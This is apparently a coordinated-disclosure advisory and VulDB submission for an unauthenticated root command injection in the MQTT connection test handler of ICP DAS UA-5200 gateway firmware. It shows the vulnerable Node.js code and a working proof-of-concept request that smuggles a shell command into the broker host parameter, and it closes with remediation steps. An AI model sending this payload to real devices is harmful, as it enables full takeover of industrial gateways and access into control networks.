# [CVE-TBD] ICP DAS UA-5200 1.4.6.0 Unauthenticated OS Command Injection in MQTT Connection Test

## VulDB Submission Fields

- Vendor: ICP DAS
- Product: UA-5200
- Version or Commit: 1.4.6.0
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/icpdas-ua-5200/03-mqttconnectiontest-command-injection
- Description:

```
The MQTTConnectionTest CGI handler of ICP DAS UA-5200 firmware v1.4.6.0 (UA-5231, OS image build 2025-06-27, tested) interpolates the first ParameterArray element into the broker host argument of the command "/app/MQTT/Broker/mqtt_connect -t test -h " + Parameter[0] + ... and passes the result to child_process.execSync in /app/Web/Server/ArmAngstromInstructionSet.js, without quoting or validation, so a semicolon in the host argument terminates the mqtt_connect invocation and starts an arbitrary shell command. The /CGI endpoint performs no authentication and the Node.js service runs as root. Reproduction: GET /CGI?RestApi=MQTTConnectionTest&ParameterArray=127.0.0.1%3Bid%3E%2Fdev%2Fshm%2Fpoc%3B%241888%24cli%24%24%24%24 returns [false], then GET /DownloadFile/poc returns "uid=0(root) gid=0(root) groups=0(root)". The same command table is also reachable through the unauthenticated Socket.IO MQTTConnectionTest event. The identical handler is present in the vendor's current v1.5.6.5 package (application files dated 2026-06-10), where the same request also executes id as root. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

### Summary

The MQTT connection test page lets an administrator verify broker reachability with a host, port, client ID, certificates and credentials. The handler builds a single command line for the vendor helper `/app/MQTT/Broker/mqtt_connect` by concatenating the request parameters without quoting, then executes it with `execSync`. The first parameter is the broker host, so a semicolon in that value executes an arbitrary command. The dispatcher is unauthenticated and the Node.js service runs as root.

### Affected Product and Firmware

- Vendor: ICP DAS Co., Ltd.
- Product: UA-5200 series IIoT edge gateway (the tested unit reports UA-5231)
- Firmware: OS image v1.4.6.0, build date 2025-06-27, SHA-256 `8168db265090cd5e2a2fff0ffb8295c6e632ac15362b57b30d6f3bae158347d4`
- The handler is implemented in `/app/Web/Server/ArmAngstromInstructionSet.js`.
- The vendor's current release is v1.5.6.5 (2026-06-30). The same vulnerable handler body is present in that package (application files dated 2026-06-10, package SHA-256 `6dd62463e43994a9f83a224f5949239c16615465fe7de302c14c4cefc04cca35`), and the PoC was reproduced with that package's web application code.

### Vulnerability Details and Root Cause

```js
// /app/Web/Server/ArmAngstromInstructionSet.js
ArmAngstromInstructionSet.prototype._MQTTConnectionTest_ = function (Parameter) {
  var execSync = require('child_process').execSync;
  var cmd = "-t test -n ", host = `-h ${Parameter[0]} `, port = `-p ${Parameter[1]} `;
  var clientID = `-i ${Parameter[2]} `;
  cmd += host + port + clientID;
  ...
  execSync("/app/MQTT/Broker/mqtt_connect " + cmd);
  ...
```

None of the values are escaped or quoted. `execSync` runs the string through `/bin/sh -c`, so `;`, `|`, `` ` `` and other metacharacters in `Parameter[0]` (or the other fields) are interpreted as shell syntax. The `/CGI` route performs no authentication.

### Vulnerable Component / Function / Call Chain

```
HTTP GET /CGI?RestApi=MQTTConnectionTest&ParameterArray=<host>$<port>$<clientid>$...
  -> app.js: app.get('/CGI', ...)                              (no authentication)
  -> CommandFunction["MQTTConnectionTest"](ParameterArray)
  -> ArmAngstromInstructionSet._MQTTConnectionTest_(Parameter)
  -> child_process.execSync('/app/MQTT/Broker/mqtt_connect -t test -h <host> -p ...')
  -> /bin/sh -c  ->  ';'  ->  arbitrary command as root
```

The same handler is also bound to the Socket.IO event `MQTTConnectionTest`.

### Authentication Requirements and Attack Conditions

- No authentication is required on `/CGI`.
- The device's HTTP management port must be reachable.
- The broker connection itself does not need to succeed; the injected command runs before the helper is invoked or when it fails.

### Proof of Concept and Reproduction

Step 1 - inject a command through the host field:

```
GET /CGI?RestApi=MQTTConnectionTest&ParameterArray=127.0.0.1%3Bid%3E%2Fdev%2Fshm%2Fpoc%3B%241888%24cli%24%24%24%24 HTTP/1.1
Host: <host>
Connection: close
```

Expected response: `[false]` (the helper cannot connect, which does not affect the injected command).

Step 2:

```
GET /DownloadFile/poc HTTP/1.1
Host: <host>
Connection: close
```

Expected response body: `uid=0(root) gid=0(root) groups=0(root)`.

Normal-input control: `GET /CGI?RestApi=MQTTConnectionTest&ParameterArray=127.0.0.1%241888%24cli%24%24%24%24` returns `[false]` and does not create `/dev/shm/poc`.

### Observed Results and Evidence

In an isolated rehosting of the vendor OS image, Step 1 returned `[false]` and Step 2 returned exactly `uid=0(root) gid=0(root) groups=0(root)`. No authentication header or cookie was sent with either request.

### Security Impact

Unauthenticated root command execution on the gateway, with the same consequences as the other command-injection handlers in this firmware: full device compromise, modification or disabling of the industrial runtime, and use of the gateway as a pivot into the control network.

### CWE and CVSS Vector

- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
- CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8)

### Related CVEs / Novelty Analysis

CVE-2026-84059 covers command injection in the `SetHostname` handler. This report is a separate handler (`MQTTConnectionTest`), a separate command construction and a separate sink. No public advisory or code reference for this handler was found in CVE/NVD records or public code search.

### Suggested Remediation

- Use `execFile('/app/MQTT/Broker/mqtt_connect', ['-t','test','-h',host,'-p',port,...])` with an argument array and no shell.
- Validate the host as an IP address or DNS name and the port as an integer.
- Require authentication on `/CGI` and Socket.IO command events.
- Run the web service as an unprivileged user.

### Disclosure Status

Reported to the vendor through the coordinated disclosure process; CVE ID requested (CVE-TBD). This directory is the public advisory.
